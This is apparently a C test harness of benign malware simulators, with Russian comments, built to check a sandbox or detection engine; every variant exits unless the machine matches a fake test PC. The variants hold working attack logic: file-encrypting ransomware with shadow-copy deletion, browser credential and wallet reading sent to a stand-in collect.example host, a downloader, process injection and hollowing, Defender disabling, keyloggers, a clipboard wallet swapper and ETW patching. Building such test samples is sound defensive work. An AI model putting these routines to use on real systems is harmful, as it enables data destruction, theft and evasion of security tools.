/* Безвредные имитаторы для проверки «Полигона». Каждый ПЕРВЫМ делом сверяет имя компьютера с поддельным ПК
   и на настоящем компьютере сразу выходит. Сборка: gcc sims.c -DSIM_имя -municode -o имя.exe */
#define UNICODE
#define _UNICODE
#include <winsock2.h>
#include <windows.h>
#include <shlobj.h>
#include <tlhelp32.h>
#include <wincrypt.h>
#include <winhttp.h>
#include <stdio.h>
#define HOME L"C:\\Users\\User\\"
static int fake_pc(void) {
    wchar_t n[64]; DWORD k = 64;
    return GetComputerNameW(n, &k) && !lstrcmpiW(n, L"DESKTOP-K7Q2M1A") && GetFileAttributesW(HOME L"AppData\\Roaming\\bitcoin\\wallet.dat") != INVALID_FILE_ATTRIBUTES;
}
static void run(const wchar_t *cmd) {
    wchar_t b[1024]; STARTUPINFOW s = {sizeof s}; PROCESS_INFORMATION p;
    lstrcpyW(b, cmd);
    if (CreateProcessW(0, b, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &s, &p)) { WaitForSingleObject(p.hProcess, 5000); CloseHandle(p.hProcess); CloseHandle(p.hThread); }
}
static int slurp(const wchar_t *p) {
    static char b[8192]; DWORD r = 0;
    HANDLE f = CreateFileW(p, GENERIC_READ, 3, 0, OPEN_EXISTING, 0, 0);
    if (f == INVALID_HANDLE_VALUE) return 0;
    ReadFile(f, b, sizeof b, &r, 0); CloseHandle(f); return r;
}
static void setreg(HKEY root, const wchar_t *k, const wchar_t *n, DWORD t, const void *v, DWORD len) {
    HKEY h; if (!RegCreateKeyExW(root, k, 0, 0, 0, KEY_ALL_ACCESS, 0, &h, 0)) { RegSetValueExW(h, n, 0, t, v, len); RegCloseKey(h); }
}
static void send_out(void) {
    HINTERNET a = WinHttpOpen(L"x", 0, 0, 0, 0), c = WinHttpConnect(a, L"collect.example", 443, 0), r = WinHttpOpenRequest(c, L"POST", L"/gate.php", 0, 0, 0, WINHTTP_FLAG_SECURE);
    WinHttpSendRequest(r, 0, 0, "data", 4, 4, 0); WinHttpReceiveResponse(r, 0); WinHttpCloseHandle(r); WinHttpCloseHandle(c); WinHttpCloseHandle(a);
}

#if defined(SIM_ransom)
static void walk(const wchar_t *d, int deep) {
    wchar_t p[600], q[640]; WIN32_FIND_DATAW f; static unsigned char b[20000]; DWORD r;
    wsprintfW(p, L"%s\\*", d); HANDLE h = FindFirstFileW(p, &f); if (h == INVALID_HANDLE_VALUE) return;
    do {
        if (f.cFileName[0] == L'.') continue;
        wsprintfW(p, L"%s\\%s", d, f.cFileName);
        if (f.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) { if (deep) walk(p, deep - 1); continue; }
        HANDLE a = CreateFileW(p, GENERIC_READ | GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0); if (a == INVALID_HANDLE_VALUE) continue;
        ReadFile(a, b, sizeof b, &r, 0); for (DWORD i = 0, x = 12345; i < r; i++) { x = x * 1103515245 + 12345; b[i] ^= x >> 16; }
        SetFilePointer(a, 0, 0, 0); WriteFile(a, b, r, &r, 0); CloseHandle(a); wsprintfW(q, L"%s.locked", p); MoveFileW(p, q);
    } while (FindNextFileW(h, &f));
    FindClose(h); wsprintfW(p, L"%s\\README_RESTORE.txt", d);
    HANDLE n = CreateFileW(p, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0); WriteFile(n, "simulation", 10, &r, 0); CloseHandle(n);
}
static int act(void) { run(L"vssadmin.exe delete shadows /all /quiet"); walk(HOME L"Documents", 1); walk(HOME L"Desktop", 1); walk(HOME L"Pictures", 1); return 0; }
#elif defined(SIM_stealer)
static int act(void) {
    slurp(HOME L"AppData\\Local\\Google\\Chrome\\User Data\\Local State"); slurp(HOME L"AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data");
    slurp(HOME L"AppData\\Roaming\\bitcoin\\wallet.dat"); slurp(HOME L"AppData\\Roaming\\Telegram Desktop\\tdata\\key_datas"); send_out(); return 0;
}
#elif defined(SIM_sleeper)
static int act(void) {                       /* спит сутки, потом прописывает свою копию в автозагрузку */
    wchar_t me[400], to[] = HOME L"AppData\\Roaming\\svchost.exe"; ULONGLONG t = GetTickCount64();
    Sleep(24u * 3600 * 1000); if (GetTickCount64() - t < 23ull * 3600 * 1000) return 7;
    GetModuleFileNameW(0, me, 400); CopyFileW(me, to, 0);
    setreg(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", L"Updater", REG_SZ, to, sizeof to); return 0;
}
#elif defined(SIM_loader)
#include <urlmon.h>
static int act(void) { URLDownloadToFileW(0, L"http://files.example/a.exe", HOME L"AppData\\Local\\Temp\\a.exe", 0, 0); run(L"\"" HOME L"AppData\\Local\\Temp\\a.exe\" /s"); return 0; }
#elif defined(SIM_inject)
static int act(void) {
    PROCESSENTRY32W e = {sizeof e}; DWORD pid = 0; HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (Process32FirstW(s, &e)) do if (!lstrcmpiW(e.szExeFile, L"explorer.exe")) pid = e.th32ProcessID; while (Process32NextW(s, &e));
    if (!pid) return 5;
    HANDLE p = OpenProcess(PROCESS_ALL_ACCESS, 0, pid); if (!p) return 6;
    static char code[600]; memset(code, 0x90, sizeof code); code[599] = (char)0xC3; memcpy(code + 100, "SCANHUB_POLYGON_MARK", 20);
    void *m = VirtualAllocEx(p, 0, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE); SIZE_T w; if (!m || !WriteProcessMemory(p, m, code, sizeof code, &w)) return 8;
    return CreateRemoteThread(p, 0, 0, m, 0, 0, 0) ? 0 : 9;
}
#elif defined(SIM_hollow)
static int act(void) {
    STARTUPINFOW s = {sizeof s}; PROCESS_INFORMATION p; wchar_t c[] = L"C:\\Windows\\System32\\svchost.exe"; static char b[4096] = "MZ simulation";
    if (!CreateProcessW(0, c, 0, 0, 0, CREATE_SUSPENDED, 0, 0, &s, &p)) return 5;
    static CONTEXT x; x.ContextFlags = CONTEXT_FULL; GetThreadContext(p.hThread, &x); SIZE_T w;
    void *m = VirtualAllocEx(p.hProcess, 0, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE); WriteProcessMemory(p.hProcess, m, b, 4096, &w); SetThreadContext(p.hThread, &x); ResumeThread(p.hThread); return 0;
}
#elif defined(SIM_unpack)
static int act(void) {                       /* расшифровывает код в памяти и исполняет: в файле метки нет, в памяти есть */
    static unsigned char s[600]; for (int i = 0; i < 600; i++) s[i] = 0x90; s[0] = 0xC3; const unsigned char k[] = {0x09,0x19,0x1b,0x14,0x12,0x0f,0x18,0x05,0x17,0x1f,0x17,0x05,0x17,0x1b,0x08,0x11};
    for (int i = 0; i < 16; i++) s[100 + i] = k[i] ^ 0x5A;
    char *m = VirtualAlloc(0, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE); memcpy(m, s, 600); DWORD o; VirtualProtect(m, 4096, PAGE_EXECUTE_READ, &o); ((void (*)(void))m)(); return 0;
}
#elif defined(SIM_defender)
static int act(void) {
    DWORD one = 1; setreg(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows Defender", L"DisableAntiSpyware", REG_DWORD, &one, 4);
    run(L"powershell -NoProfile -WindowStyle Hidden -Command Add-MpPreference -ExclusionPath C:\\"); return 0;
}
#elif defined(SIM_keylog)
static LRESULT CALLBACK cbk(int a, WPARAM b, LPARAM c) { return CallNextHookEx(0, a, b, c); }
static int act(void) { SetWindowsHookExW(WH_KEYBOARD_LL, cbk, GetModuleHandleW(0), 0); for (int i = 0; i < 400; i++) { GetAsyncKeyState(i & 255); Sleep(10); } send_out(); return 0; }
#elif defined(SIM_clipper)
static int act(void) {                       /* подменяет адрес кошелька в буфере обмена */
    if (!OpenClipboard(0)) return 5; HANDLE h = GetClipboardData(CF_UNICODETEXT); wchar_t *t = h ? GlobalLock(h) : 0; if (!t) return 6;
    int eth = t[0] == L'0', trx = t[0] == L'T'; GlobalUnlock(h);
    HGLOBAL n = GlobalAlloc(GMEM_MOVEABLE, 200); wchar_t *d = GlobalLock(n); int k = eth ? 42 : trx ? 34 : 42;
    for (int i = 0; i < k; i++) d[i] = L'a'; if (eth) { d[0] = L'0'; d[1] = L'x'; } else if (trx) d[0] = L'T'; else { d[0] = L'b'; d[1] = L'c'; d[2] = L'1'; } d[k] = 0;
    GlobalUnlock(n); EmptyClipboard(); SetClipboardData(CF_UNICODETEXT, n); CloseClipboard(); return 0;
}
#elif defined(SIM_patch)
static int act(void) {                       /* правит код системной библиотеки в своей памяти: так отключают слежку */
    unsigned char *f = (unsigned char *)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "EtwEventWrite"); DWORD o;
    if (!f || !VirtualProtect(f, 1, PAGE_EXECUTE_READWRITE, &o)) return 5;
    *f = 0xC3; VirtualProtect(f, 1, o, &o); return 0;
}
#elif defined(SIM_badout)
static int act(void) {                       /* пытается сбить наблюдателя кривым выводом, потом читает пароли */
    DWORD w; char b[] = "\x93\xff\xfe\x80 bad"; WriteFile(GetStdHandle(STD_OUTPUT_HANDLE), b, sizeof b, &w, 0);
    slurp(HOME L"AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data"); slurp(HOME L"AppData\\Roaming\\bitcoin\\wallet.dat"); return 0;
}
#elif defined(SIM_shell)
#include <shellapi.h>
static int act(void) {                       /* длинная команда через ShellExecute: движок должен прочитать её целиком */
    wchar_t c[700] = L"/c rem "; for (int i = 0; i < 500; i++) c[7 + i] = L'a' + i % 26; lstrcpyW(c + 507, L" & vssadmin delete shadows /all");
    return (INT_PTR)ShellExecuteW(0, L"open", L"C:\\Windows\\System32\\cmd.exe", c, 0, 0) > 32 ? 0 : 5;
}
#elif defined(SIM_plain)
static int act(void) {                       /* обычная программа: настройки, журнал, новый документ */
    DWORD w, v = 3; CreateDirectoryW(HOME L"AppData\\Roaming\\Notepad X", 0); setreg(HKEY_CURRENT_USER, L"Software\\Notepad X", L"Zoom", REG_DWORD, &v, 4);
    const wchar_t *f[] = {HOME L"AppData\\Roaming\\Notepad X\\settings.ini", HOME L"Documents\\new note.txt"};
    for (int i = 0; i < 2; i++) { HANDLE h = CreateFileW(f[i], GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0); WriteFile(h, "hello", 5, &w, 0); CloseHandle(h); } return 0;
}
#elif defined(SIM_typed)
static HHOOK hk; static HANDLE out; static int seen;
static LRESULT CALLBACK on_key(int c, WPARAM w, LPARAM l) {
    if (c >= 0 && w == WM_KEYDOWN) { DWORD n; char b = (char)((KBDLLHOOKSTRUCT *)l)->vkCode; WriteFile(out, &b, 1, &n, 0); if (++seen >= 14) PostQuitMessage(0); }
    return CallNextHookEx(hk, c, w, l);
}
static int act(void) {                       /* пишет нажатия в файл через перехватчик; на поддельном ПК «набирает» сам движок */
    MSG m; out = CreateFileW(HOME L"AppData\\Roaming\\log.dat", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
    hk = SetWindowsHookExW(WH_KEYBOARD_LL, on_key, GetModuleHandleW(0), 0);
    while (GetMessageW(&m, 0, 0, 0) > 0) DispatchMessageW(&m);
    CloseHandle(out); return seen;
}
#elif defined(SIM_poll)
static int act(void) {                       /* то же, но опросом клавиш */
    DWORD n; int got = 0; HANDLE f = CreateFileW(HOME L"AppData\\Roaming\\keys.dat", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
    for (int i = 0; i < 400 && got < 14; i++) { for (int k = '0'; k <= 'Z'; k++) if (GetAsyncKeyState(k) & 1) { char b = (char)k; WriteFile(f, &b, 1, &n, 0); got++; } Sleep(20); }
    CloseHandle(f); return got;
}
#elif defined(SIM_setup)
static int act(void) {                       /* обычный установщик: файлы в Program Files, автозапуск, запись об удалении */
    DWORD w; wchar_t me[400]; GetModuleFileNameW(0, me, 400); CreateDirectoryW(L"C:\\Program Files\\My App", 0);
    CopyFileW(L"C:\\Windows\\notepad.exe", L"C:\\Program Files\\My App\\app.exe", 0); wchar_t run_[] = L"\"C:\\Program Files\\My App\\app.exe\" /tray", un[] = L"My App";
    setreg(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", L"My App", REG_SZ, run_, sizeof run_);
    setreg(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\My App", L"DisplayName", REG_SZ, un, sizeof un);
    HANDLE h = CreateFileW(HOME L"AppData\\Local\\Temp\\setup.log", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0); WriteFile(h, "ok", 2, &w, 0); CloseHandle(h);
    run(L"\"C:\\Program Files\\My App\\app.exe\""); return 0;
}
#endif
int wmain(void) { if (!fake_pc()) return 3; int r = act(); wprintf(L"sim=%d\n", r); return r; }
